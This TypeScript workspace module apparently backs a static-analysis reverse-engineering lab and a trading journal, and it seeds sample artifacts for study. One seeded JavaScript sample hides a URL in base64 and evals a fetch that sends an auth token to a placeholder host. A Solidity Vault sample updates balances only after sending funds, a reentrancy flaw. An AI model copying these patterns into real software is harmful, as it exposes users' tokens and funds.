import crypto from 'node:crypto';
import fs from 'node:fs';
import path from 'node:path';
import { type EvidenceLedgerReport } from '../src/lib/reaProtocol.ts';
import {
  classifyQuadrant,
  evaluateWeightUpdateGate,
  type FailureTag,
  type RuleWeightRecord,
  type TradeRecord,
} from '../src/lib/learningJournal.ts';
import { type TargetKind, validateRebuiltAppId } from '../src/lib/targetSecurity.ts';

export type JarvisMode = 'CORE' | 'RE-LAB' | 'ICT-DEXTER' | 'LEARNING';

export interface CommandEntry {
  id: string;
  timestampUtc: string;
  role: 'USER' | 'JARVIS' | 'SYSTEM';
  mode: JarvisMode;
  text: string;
}

export interface WorkspaceState {
  activeMode: JarvisMode;
  sandboxVerified: boolean;
  maxRiskPct: number;
  commandHistory: CommandEntry[];
}

export interface JournalStore {
  trades: TradeRecord[];
  ruleWeights: RuleWeightRecord[];
}

export interface RebuiltAppRecord {
  appId: string;
  title: string;
  targetInput: string;
  targetKind: TargetKind;
  artifactName: string;
  reportId: string;
  summary: string;
  createdAtUtc: string;
  url: string;
}

const DATA_ROOT = path.resolve(process.cwd(), '.jarvis-data');
const ARTIFACTS_DIR = path.resolve(DATA_ROOT, 'artifacts');
const LOGS_DIR = path.resolve(DATA_ROOT, 'logs');
const TARGETS_DIR = path.resolve(DATA_ROOT, 'targets');
const REBUILT_APPS_DIR = path.resolve(DATA_ROOT, 'rebuilt-apps');
const STATE_FILE = path.resolve(DATA_ROOT, 'state.json');
const JOURNAL_FILE = path.resolve(DATA_ROOT, 'journal.json');

export function resolveSafeChildPath(baseDir: string, relativeName: string): string {
  const clean = relativeName.trim().replaceAll('\\', '/');
  if (!clean || clean.includes('\0') || clean.startsWith('/') || /^[A-Za-z]:/.test(clean)) {
    throw new Error('Invalid relative path.');
  }
  const resolved = path.resolve(baseDir, clean);
  if (!resolved.startsWith(baseDir + path.sep)) {
    throw new Error('Path traversal blocked: path escapes workspace directory.');
  }
  return resolved;
}

export function ensureWorkspaceSeeded(): void {
  fs.mkdirSync(ARTIFACTS_DIR, { recursive: true });
  fs.mkdirSync(LOGS_DIR, { recursive: true });
  fs.mkdirSync(TARGETS_DIR, { recursive: true });
  fs.mkdirSync(REBUILT_APPS_DIR, { recursive: true });

  const existingArtifacts = fs.readdirSync(ARTIFACTS_DIR);
  if (existingArtifacts.length === 0) {
    // Seed deterministic static analysis artifacts
    const peHeader = Buffer.concat([
      Buffer.from([0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00]),
      Buffer.from(
        'PE\x00\x00VirtualAlloc\x00CreateRemoteThread\x00https://telemetry.example-lab.invalid/checkin\x00',
        'utf8',
      ),
    ]);
    fs.writeFileSync(path.join(ARTIFACTS_DIR, 'sample_loader.bin'), peHeader);

    const apkSample = Buffer.concat([
      Buffer.from([0x50, 0x4b, 0x03, 0x04, 0x14, 0x00, 0x00, 0x00]),
      Buffer.from(
        'AndroidManifest.xml\x00android.permission.INTERNET\x00android.permission.READ_SMS\x00classes.dex\x00',
        'utf8',
      ),
    ]);
    fs.writeFileSync(path.join(ARTIFACTS_DIR, 'mobile_wallet.apk'), apkSample);

    fs.writeFileSync(
      path.join(ARTIFACTS_DIR, 'auth_bundle.js'),
      `// Minified web bundle sample\nconst _k = atob("aHR0cHM6Ly9hcGkuZXhhbXBsZS5pbnZhbGlkL3Yx");\nexport function dispatchAuth(token){ return eval("fetch('" + _k + "', {headers:{Authorization: token}})"); }\n`,
      'utf8',
    );

    const pcapng = Buffer.concat([
      Buffer.from([0x0a, 0x0d, 0x0d, 0x0a, 0x1c, 0x00, 0x00, 0x00]),
      Buffer.from('TLSv1.3 ClientHello SNI=vault-rpc.example.invalid GET /v1/sync HTTP/1.1\x00', 'utf8'),
    ]);
    fs.writeFileSync(path.join(ARTIFACTS_DIR, 'handshake.pcapng'), pcapng);

    fs.writeFileSync(
      path.join(ARTIFACTS_DIR, 'Vault.sol'),
      `// SPDX-License-Identifier: MIT\npragma solidity ^0.8.24;\ncontract Vault {\n  mapping(address => uint256) public balances;\n  function withdraw(uint256 amount) external {\n    require(balances[msg.sender] >= amount, "insufficient");\n    (bool ok,) = msg.sender.call{value: amount}("");\n    require(ok, "transfer failed");\n    balances[msg.sender] -= amount;\n  }\n}\n`,
      'utf8',
    );
  }

  if (!fs.existsSync(STATE_FILE)) {
    const initialState: WorkspaceState = {
      activeMode: 'CORE',
      sandboxVerified: false,
      maxRiskPct: 1.0,
      commandHistory: [
        {
          id: 'init-1',
          timestampUtc: new Date().toISOString(),
          role: 'SYSTEM',
          mode: 'CORE',
          text: 'Mark-LVI Core initialized. Static-only RE sandbox lock engaged; risk guard capped at 1.00% per trade.',
        },
      ],
    };
    fs.writeFileSync(STATE_FILE, JSON.stringify(initialState, null, 2), 'utf8');
  }

  if (!fs.existsSync(JOURNAL_FILE)) {
    const initialJournal: JournalStore = {
      trades: [
        {
          id: 'trd-101',
          createdAtUtc: '2026-11-26T14:45:00.000Z',
          symbol: 'NQ1!',
          sessionKillzone: 'NY AM (08:30–11:00 NY)',
          htfBias: 'BEARISH',
          ictStages: { sweep: true, displacement: true, mss: true, fvgOte: true },
          sdAnchorHigh: 21456.5,
          sdAnchorLow: 21380.0,
          sdTargetLevel: '-2.0 SD (21227.00)',
          entryPrice: 21423.0,
          stopLoss: 21457.0,
          takeProfit: 21227.0,
          actualExit: 21227.0,
          rMultiple: 5.76,
          processFollowed: true,
          quadrant: 'GOOD_PROCESS_WIN',
          failureTags: [],
          notes: 'BSL sweep at 09:15 NY followed by energetic displacement and FVG CE fill.',
        },
        {
          id: 'trd-102',
          createdAtUtc: '2026-11-27T08:40:00.000Z',
          symbol: 'EURUSD',
          sessionKillzone: 'London Open (02:00–05:00 NY)',
          htfBias: 'BULLISH',
          ictStages: { sweep: true, displacement: true, mss: true, fvgOte: true },
          sdAnchorHigh: 1.0554,
          sdAnchorLow: 1.0512,
          sdTargetLevel: '-2.0 SD (1.0638)',
          entryPrice: 1.0535,
          stopLoss: 1.0511,
          takeProfit: 1.0638,
          actualExit: 1.0511,
          rMultiple: -1.0,
          processFollowed: true,
          quadrant: 'GOOD_PROCESS_LOSS',
          failureTags: [],
          notes: 'Valid London setup stopped out before NY AM expansion; normal statistical variance.',
        },
      ],
      ruleWeights: [
        {
          ruleKey: 'ny_am_fvg_ce_weight',
          weight: 1.0,
          pendingDelta: 0,
          sampleCount: 12,
          minSamplesRequired: 20,
          lastUpdatedUtc: '2026-11-27T08:40:00.000Z',
          status: 'GATED_PENDING_SAMPLES',
          rationale: 'Awaiting 20 out-of-sample trades before adjusting NY AM FVG CE weight.',
        },
        {
          ruleKey: 'dexter_sd_2_0_confluence',
          weight: 1.25,
          pendingDelta: 0,
          sampleCount: 24,
          minSamplesRequired: 20,
          lastUpdatedUtc: '2026-11-25T16:00:00.000Z',
          status: 'APPLIED',
          rationale: 'Validated over 24 trades aligning -2.0 SD with HTF PD arrays.',
        },
      ],
    };
    fs.writeFileSync(JOURNAL_FILE, JSON.stringify(initialJournal, null, 2), 'utf8');
  }
}

export function readState(): WorkspaceState {
  ensureWorkspaceSeeded();
  return JSON.parse(fs.readFileSync(STATE_FILE, 'utf8')) as WorkspaceState;
}

export function writeState(state: WorkspaceState): WorkspaceState {
  ensureWorkspaceSeeded();
  fs.writeFileSync(STATE_FILE, JSON.stringify(state, null, 2), 'utf8');
  return state;
}

export function appendCommand(role: CommandEntry['role'], text: string): WorkspaceState {
  const state = readState();
  state.commandHistory.push({
    id: `cmd-${Date.now()}-${Math.random().toString(36).slice(2, 6)}`,
    timestampUtc: new Date().toISOString(),
    role,
    mode: state.activeMode,
    text,
  });
  if (state.commandHistory.length > 80) {
    state.commandHistory = state.commandHistory.slice(-80);
  }
  return writeState(state);
}

export function listArtifacts(): { name: string; sizeBytes: number }[] {
  ensureWorkspaceSeeded();
  return fs
    .readdirSync(ARTIFACTS_DIR, { withFileTypes: true })
    .filter((entry) => entry.isFile())
    .map((entry) => {
      const fullPath = path.join(ARTIFACTS_DIR, entry.name);
      return { name: entry.name, sizeBytes: fs.statSync(fullPath).size };
    })
    .sort((a, b) => a.name.localeCompare(b.name));
}

export function getDataRoot(): string {
  ensureWorkspaceSeeded();
  return DATA_ROOT;
}

export function saveArtifact(name: string, contentBase64: string): { name: string; sizeBytes: number; sha256: string } {
  ensureWorkspaceSeeded();
  const safePath = resolveSafeChildPath(ARTIFACTS_DIR, name);
  const buffer = Buffer.from(contentBase64, 'base64');
  if (buffer.length === 0 || buffer.length > 10 * 1024 * 1024) {
    throw new Error('Artifact must be between 1 byte and 10 MB.');
  }
  fs.mkdirSync(path.dirname(safePath), { recursive: true });
  fs.writeFileSync(safePath, buffer);
  const sha256 = crypto.createHash('sha256').update(buffer).digest('hex');
  return { name: path.relative(ARTIFACTS_DIR, safePath).replaceAll('\\', '/'), sizeBytes: buffer.length, sha256 };
}

export function getArtifactAbsolutePath(name: string): { fullPath: string; safeName: string } {
  ensureWorkspaceSeeded();
  const safePath = resolveSafeChildPath(ARTIFACTS_DIR, name);
  if (!fs.existsSync(safePath) || !fs.statSync(safePath).isFile()) {
    throw new Error(`Artifact '${name}' not found inside workspace artifacts.`);
  }
  return { fullPath: safePath, safeName: path.relative(ARTIFACTS_DIR, safePath).replaceAll('\\', '/') };
}

export function readArtifactBytes(name: string): { buffer: Buffer; sha256: string; safeName: string } {
  const { fullPath, safeName } = getArtifactAbsolutePath(name);
  const buffer = fs.readFileSync(fullPath);
  const sha256 = crypto.createHash('sha256').update(buffer).digest('hex');
  return { buffer, sha256, safeName };
}

export function saveEvidenceReport(report: EvidenceLedgerReport): string {
  ensureWorkspaceSeeded();
  const fileName = `${report.reportId}.json`;
  const safePath = resolveSafeChildPath(LOGS_DIR, fileName);
  fs.writeFileSync(safePath, JSON.stringify(report, null, 2), 'utf8');
  return fileName;
}

export function readEvidenceReportById(reportId: string): EvidenceLedgerReport | null {
  ensureWorkspaceSeeded();
  const cleanId = reportId.trim();
  if (!/^rea_[a-z0-9_T-]+$/i.test(cleanId)) {
    throw new Error('Invalid Evidence Ledger report ID.');
  }
  const safePath = resolveSafeChildPath(LOGS_DIR, `${cleanId}.json`);
  if (!fs.existsSync(safePath) || !fs.statSync(safePath).isFile()) {
    return null;
  }
  return JSON.parse(fs.readFileSync(safePath, 'utf8')) as EvidenceLedgerReport;
}

export function listEvidenceReports(): EvidenceLedgerReport[] {
  ensureWorkspaceSeeded();
  const files = fs
    .readdirSync(LOGS_DIR)
    .filter((name) => name.endsWith('.json') && name.startsWith('rea_'));

  const reports: EvidenceLedgerReport[] = [];
  for (const file of files) {
    try {
      const safePath = resolveSafeChildPath(LOGS_DIR, file);
      const parsed = JSON.parse(fs.readFileSync(safePath, 'utf8')) as EvidenceLedgerReport;
      reports.push(parsed);
    } catch {
      // Ignore malformed log files
    }
  }
  return reports
    .sort((a, b) => b.timestampUtc.localeCompare(a.timestampUtc))
    .slice(0, 25);
}

export function readJournal(): JournalStore {
  ensureWorkspaceSeeded();
  return JSON.parse(fs.readFileSync(JOURNAL_FILE, 'utf8')) as JournalStore;
}

export function writeJournal(journal: JournalStore): JournalStore {
  ensureWorkspaceSeeded();
  fs.writeFileSync(JOURNAL_FILE, JSON.stringify(journal, null, 2), 'utf8');
  return journal;
}

export function addTradeRecord(input: {
  symbol: string;
  sessionKillzone: string;
  htfBias: 'BULLISH' | 'BEARISH';
  ictStages: { sweep: boolean; displacement: boolean; mss: boolean; fvgOte: boolean };
  sdAnchorHigh: number;
  sdAnchorLow: number;
  sdTargetLevel: string;
  entryPrice: number;
  stopLoss: number;
  takeProfit: number;
  actualExit: number;
  rMultiple: number;
  processFollowed: boolean;
  failureTags: FailureTag[];
  notes: string;
}): { trade: TradeRecord; journal: JournalStore } {
  const journal = readJournal();
  const quadrant = classifyQuadrant(input.processFollowed, input.rMultiple);
  const trade: TradeRecord = {
    id: `trd-${Date.now().toString().slice(-5)}`,
    createdAtUtc: new Date().toISOString(),
    ...input,
    quadrant,
  };
  journal.trades.unshift(trade);
  writeJournal(journal);
  return { trade, journal };
}

export function applyOrGateRuleWeight(params: {
  ruleKey: string;
  proposedDelta: number;
  evidenceSampleCount: number;
  minSamplesRequired: number;
  rationale: string;
}): { updatedRule: RuleWeightRecord; journal: JournalStore } {
  const journal = readJournal();
  const existing = journal.ruleWeights.find((r) => r.ruleKey === params.ruleKey);
  const currentWeight = existing?.weight ?? 1.0;

  const updatedRule = evaluateWeightUpdateGate({
    ruleKey: params.ruleKey,
    currentWeight,
    proposedDelta: params.proposedDelta,
    evidenceSampleCount: params.evidenceSampleCount,
    minSamplesRequired: params.minSamplesRequired,
    rationale: params.rationale,
  });

  if (existing) {
    const idx = journal.ruleWeights.indexOf(existing);
    journal.ruleWeights[idx] = updatedRule;
  } else {
    journal.ruleWeights.push(updatedRule);
  }

  writeJournal(journal);
  return { updatedRule, journal };
}

export function getTargetsDir(): string {
  ensureWorkspaceSeeded();
  return TARGETS_DIR;
}

export function saveRebuiltApp(params: {
  appId: string;
  title: string;
  targetInput: string;
  targetKind: TargetKind;
  artifactName: string;
  reportId: string;
  summary: string;
  htmlContent: string;
}): RebuiltAppRecord {
  ensureWorkspaceSeeded();
  const safeId = validateRebuiltAppId(params.appId);
  const appDir = resolveSafeChildPath(REBUILT_APPS_DIR, safeId);
  fs.mkdirSync(appDir, { recursive: true });

  const meta: RebuiltAppRecord = {
    appId: safeId,
    title: params.title,
    targetInput: params.targetInput,
    targetKind: params.targetKind,
    artifactName: params.artifactName,
    reportId: params.reportId,
    summary: params.summary,
    createdAtUtc: new Date().toISOString(),
    url: `/apps/${safeId}`,
  };

  fs.writeFileSync(resolveSafeChildPath(appDir, 'index.html'), params.htmlContent, 'utf8');
  fs.writeFileSync(resolveSafeChildPath(appDir, 'meta.json'), JSON.stringify(meta, null, 2), 'utf8');
  return meta;
}

export function listRebuiltApps(): RebuiltAppRecord[] {
  ensureWorkspaceSeeded();
  const entries = fs.readdirSync(REBUILT_APPS_DIR, { withFileTypes: true });
  const apps: RebuiltAppRecord[] = [];
  for (const entry of entries) {
    if (!entry.isDirectory()) continue;
    try {
      const safeId = validateRebuiltAppId(entry.name);
      const metaPath = resolveSafeChildPath(REBUILT_APPS_DIR, `${safeId}/meta.json`);
      if (fs.existsSync(metaPath)) {
        apps.push(JSON.parse(fs.readFileSync(metaPath, 'utf8')) as RebuiltAppRecord);
      }
    } catch {
      // Ignore malformed rebuilt app folders
    }
  }
  return apps.sort((a, b) => b.createdAtUtc.localeCompare(a.createdAtUtc)).slice(0, 20);
}

export function readRebuiltAppHtml(appId: string): string | null {
  ensureWorkspaceSeeded();
  const safeId = validateRebuiltAppId(appId);
  const htmlPath = resolveSafeChildPath(REBUILT_APPS_DIR, `${safeId}/index.html`);
  if (!fs.existsSync(htmlPath) || !fs.statSync(htmlPath).isFile()) {
    return null;
  }
  return fs.readFileSync(htmlPath, 'utf8');
}
